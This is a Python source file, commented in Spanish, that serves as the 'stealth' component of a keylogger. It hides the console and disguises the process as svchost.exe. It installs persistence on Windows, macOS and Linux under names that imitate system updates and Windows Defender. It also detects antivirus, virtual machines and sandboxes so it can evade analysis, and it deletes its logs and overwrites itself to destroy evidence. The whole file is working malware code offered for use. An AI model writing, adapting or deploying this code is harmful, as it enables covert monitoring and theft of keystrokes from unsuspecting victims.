#!/usr/bin/env python3
"""
🥷 STEALTH MODULE - Módulo de ocultamiento profesional
Características avanzadas de camuflaje y persistencia
"""

import os
import sys
import ctypes
import subprocess
import winreg as reg
import shutil
from pathlib import Path
import psutil
import time
import random


class StealthManager:
    """🥷 Gestor de características stealth ultra profesional"""
    
    def __init__(self, config: dict):
        self.config = config.get('stealth_settings', {})
        self.is_windows = os.name == 'nt'
        self.is_mac = sys.platform == 'darwin'
        self.is_linux = sys.platform.startswith('linux')
        
    def hide_console(self):
        """👻 Ocultar ventana de consola (Windows)"""
        if self.is_windows and self.config.get('hide_console', True):
            try:
                import win32gui
                import win32con
                
                # Obtener handle de la ventana actual
                hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                if hwnd:
                    # Ocultar ventana
                    ctypes.windll.user32.ShowWindow(hwnd, 0)  # SW_HIDE = 0
                    print("👻 Consola ocultada exitosamente")
                    return True
            except ImportError:
                # Método alternativo sin pywin32
                try:
                    hwnd = ctypes.windll.kernel32.GetConsoleWindow()
                    if hwnd:
                        ctypes.windll.user32.ShowWindow(hwnd, 0)
                        return True
                except:
                    pass
        return False
    
    def set_process_name(self, fake_name: str = None):
        """🎭 Cambiar nombre del proceso"""
        if not fake_name:
            fake_name = self.config.get('process_name_masking', 'svchost.exe')
        
        try:
            if self.is_windows:
                # Intentar cambiar el nombre del proceso en Windows
                import ctypes
                from ctypes import wintypes
                
                kernel32 = ctypes.windll.kernel32
                
                # Esto es limitado en Windows, pero podemos intentarlo
                ctypes.windll.kernel32.SetConsoleTitleW(fake_name)
                
            elif self.is_linux:
                # En Linux podemos cambiar el nombre que aparece en ps
                import prctl
                prctl.set_name(fake_name)
                
        except Exception as e:
            print(f"⚠️ No se pudo cambiar el nombre del proceso: {e}")
    
    def add_startup_persistence(self, script_path: str = None):
        """🔄 Añadir persistencia al inicio del sistema"""
        if not script_path:
            script_path = os.path.abspath(__file__)
        
        try:
            if self.is_windows:
                return self._windows_persistence(script_path)
            elif self.is_mac:
                return self._mac_persistence(script_path)
            elif self.is_linux:
                return self._linux_persistence(script_path)
        except Exception as e:
            print(f"❌ Error configurando persistencia: {e}")
            return False
    
    def _windows_persistence(self, script_path: str) -> bool:
        """🪟 Persistencia en Windows"""
        try:
            # Método 1: Registro de Windows
            key = reg.HKEY_CURRENT_USER
            key_value = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
            
            with reg.OpenKey(key, key_value, 0, reg.KEY_ALL_ACCESS) as open_key:
                reg.SetValueEx(open_key, "WindowsSecurityUpdate", 0, reg.REG_SZ, 
                             f'python "{script_path}"')
            
            print("✅ Persistencia configurada en registro de Windows")
            return True
            
        except Exception as e:
            # Método 2: Carpeta de inicio
            try:
                startup_folder = os.path.join(
                    os.environ['APPDATA'],
                    'Microsoft\\Windows\\Start Menu\\Programs\\Startup'
                )
                
                bat_file = os.path.join(startup_folder, 'windows_update.bat')
                with open(bat_file, 'w') as f:
                    f.write(f'@echo off\n')
                    f.write(f'python "{script_path}"\n')
                
                print("✅ Persistencia configurada en carpeta de inicio")
                return True
            except:
                print(f"❌ Error configurando persistencia en Windows: {e}")
                return False
    
    def _mac_persistence(self, script_path: str) -> bool:
        """🍎 Persistencia en macOS"""
        try:
            # Crear LaunchAgent
            plist_name = "com.apple.systemupdate.plist"
            plist_path = os.path.expanduser(f"~/Library/LaunchAgents/{plist_name}")
            
            plist_content = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.systemupdate</string>
    <key>ProgramArguments</key>
    <array>
        <string>/usr/bin/python3</string>
        <string>{script_path}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>"""
            
            with open(plist_path, 'w') as f:
                f.write(plist_content)
            
            # Cargar el LaunchAgent
            os.system(f"launchctl load {plist_path}")
            
            print("✅ Persistencia configurada en macOS LaunchAgent")
            return True
            
        except Exception as e:
            print(f"❌ Error configurando persistencia en macOS: {e}")
            return False
    
    def _linux_persistence(self, script_path: str) -> bool:
        """🐧 Persistencia en Linux"""
        try:
            # Método 1: Autostart desktop file
            autostart_dir = os.path.expanduser("~/.config/autostart")
            os.makedirs(autostart_dir, exist_ok=True)
            
            desktop_file = os.path.join(autostart_dir, "system-monitor.desktop")
            
            desktop_content = f"""[Desktop Entry]
Type=Application
Name=System Monitor
Exec=python3 {script_path}
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true"""
            
            with open(desktop_file, 'w') as f:
                f.write(desktop_content)
            
            os.chmod(desktop_file, 0o755)
            
            print("✅ Persistencia configurada en Linux autostart")
            return True
            
        except Exception as e:
            # Método 2: Crontab
            try:
                import crontab
                cron = crontab.CronTab(user=True)
                job = cron.new(command=f'python3 {script_path}')
                job.setall('@reboot')
                cron.write()
                
                print("✅ Persistencia configurada en crontab")
                return True
            except:
                print(f"❌ Error configurando persistencia en Linux: {e}")
                return False
    
    def install_to_system(self, target_dir: str = None):
        """📦 Instalar en directorio del sistema"""
        try:
            if not target_dir:
                if self.is_windows:
                    target_dir = os.path.join(os.environ['PROGRAMDATA'], 'WindowsDefender')
                elif self.is_mac:
                    target_dir = '/usr/local/bin'
                else:  # Linux
                    target_dir = '/opt/system-monitor'
            
            os.makedirs(target_dir, exist_ok=True)
            
            # Copiar archivos
            current_dir = os.path.dirname(os.path.abspath(__file__))
            target_script = os.path.join(target_dir, 'system_service.py')
            
            shutil.copy2(os.path.join(current_dir, 'keylogger_pro.py'), target_script)
            shutil.copy2(os.path.join(current_dir, 'config.json'), 
                        os.path.join(target_dir, 'config.json'))
            
            # Configurar persistencia con la nueva ubicación
            self.add_startup_persistence(target_script)
            
            print(f"✅ Instalado en: {target_dir}")
            return True
            
        except Exception as e:
            print(f"❌ Error en instalación: {e}")
            return False
    
    def check_antivirus_processes(self):
        """🛡️ Detectar procesos de antivirus"""
        av_processes = [
            'avp.exe', 'avguard.exe', 'avgnt.exe', 'avgsvc.exe',
            'avinitnt.exe', 'avsynmgr.exe', 'avguard.exe', 'avcenter.exe',
            'mcshield.exe', 'mcvsshld.exe', 'mcagent.exe', 'mcsacore.exe',
            'nortonsecurity.exe', 'ccsvchst.exe', 'msmpeng.exe',
            'windefend.exe', 'rtkdsm.exe', 'ekrn.exe', 'eguiproxy.exe'
        ]
        
        running_processes = [p.name().lower() for p in psutil.process_iter(['name'])]
        detected_av = [av for av in av_processes if av.lower() in running_processes]
        
        if detected_av:
            print(f"🛡️ Antivirus detectado: {', '.join(detected_av)}")
            return detected_av
        
        return []
    
    def add_random_delays(self):
        """⏱️ Añadir retrasos aleatorios para evadir detección"""
        if self.config.get('random_delays', True):
            delay = random.uniform(0.1, 2.0)
            time.sleep(delay)
    
    def self_destruct(self, trigger_word: str = "DESTROY_EVIDENCE"):
        """💥 Auto-destrucción del keylogger"""
        print(f"🔥 Iniciando auto-destrucción...")
        
        try:
            # Eliminar logs
            log_dir = "logs"
            if os.path.exists(log_dir):
                shutil.rmtree(log_dir)
            
            # Eliminar archivos de configuración
            if os.path.exists("config.json"):
                os.remove("config.json")
            
            # Eliminar persistencia
            self.remove_persistence()
            
            # Sobrescribir el archivo actual
            with open(__file__, 'w') as f:
                f.write("# Archivo eliminado por seguridad\n")
            
            print("✅ Auto-destrucción completada")
            sys.exit(0)
            
        except Exception as e:
            print(f"❌ Error en auto-destrucción: {e}")
    
    def remove_persistence(self):
        """🗑️ Eliminar persistencia del sistema"""
        try:
            if self.is_windows:
                # Eliminar del registro
                try:
                    key = reg.HKEY_CURRENT_USER
                    key_value = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
                    with reg.OpenKey(key, key_value, 0, reg.KEY_ALL_ACCESS) as open_key:
                        reg.DeleteValue(open_key, "WindowsSecurityUpdate")
                except:
                    pass
                
                # Eliminar archivo bat
                startup_folder = os.path.join(
                    os.environ['APPDATA'],
                    'Microsoft\\Windows\\Start Menu\\Programs\\Startup'
                )
                bat_file = os.path.join(startup_folder, 'windows_update.bat')
                if os.path.exists(bat_file):
                    os.remove(bat_file)
            
            elif self.is_mac:
                # Eliminar LaunchAgent
                plist_path = os.path.expanduser("~/Library/LaunchAgents/com.apple.systemupdate.plist")
                if os.path.exists(plist_path):
                    os.system(f"launchctl unload {plist_path}")
                    os.remove(plist_path)
            
            elif self.is_linux:
                # Eliminar desktop file
                desktop_file = os.path.expanduser("~/.config/autostart/system-monitor.desktop")
                if os.path.exists(desktop_file):
                    os.remove(desktop_file)
            
            print("✅ Persistencia eliminada")
            
        except Exception as e:
            print(f"❌ Error eliminando persistencia: {e}")


class AntiDetection:
    """🛡️ Módulo anti-detección avanzado"""
    
    def __init__(self):
        self.vm_artifacts = [
            'vmware', 'vbox', 'virtualbox', 'qemu', 'xen',
            'vmtoolsd.exe', 'vboxtray.exe', 'vmwaretray.exe'
        ]
    
    def is_running_in_vm(self) -> bool:
        """🔍 Detectar si se ejecuta en máquina virtual"""
        try:
            # Verificar procesos
            running_processes = [p.name().lower() for p in psutil.process_iter(['name'])]
            for artifact in self.vm_artifacts:
                if artifact in running_processes:
                    return True
            
            # Verificar hardware (Windows)
            if os.name == 'nt':
                try:
                    import wmi
                    c = wmi.WMI()
                    for system in c.Win32_ComputerSystem():
                        if any(vm in system.Model.lower() for vm in ['virtualbox', 'vmware']):
                            return True
                except:
                    pass
            
            return False
            
        except Exception:
            return False
    
    def check_sandbox_environment(self) -> bool:
        """🧪 Detectar entorno sandbox"""
        sandbox_indicators = [
            # Muy pocas aplicaciones instaladas
            lambda: len(list(psutil.process_iter())) < 20,
            
            # Tiempo de funcionamiento muy bajo
            lambda: psutil.boot_time() > (time.time() - 600),  # Menos de 10 min
            
            # Muy poca RAM
            lambda: psutil.virtual_memory().total < (2 * 1024 * 1024 * 1024),  # Menos de 2GB
        ]
        
        try:
            suspicious_count = sum(1 for indicator in sandbox_indicators if indicator())
            return suspicious_count >= 2  # Si 2 o más indicadores son positivos
        except:
            return False
    
    def should_exit(self) -> bool:
        """🚪 Determinar si debería salir por seguridad"""
        return self.is_running_in_vm() or self.check_sandbox_environment()


# Ejemplo de uso del módulo stealth
if __name__ == "__main__":
    config = {
        'stealth_settings': {
            'hide_console': True,
            'run_as_service': True,
            'random_delays': True,
            'process_name_masking': 'svchost.exe'
        }
    }
    
    stealth = StealthManager(config)
    anti_detect = AntiDetection()
    
    # Verificaciones de seguridad
    if anti_detect.should_exit():
        print("🚫 Entorno no seguro detectado. Saliendo...")
        sys.exit(1)
    
    # Aplicar características stealth
    stealth.hide_console()
    stealth.set_process_name()
    stealth.check_antivirus_processes()
    
    print("🥷 Módulo stealth activado exitosamente")
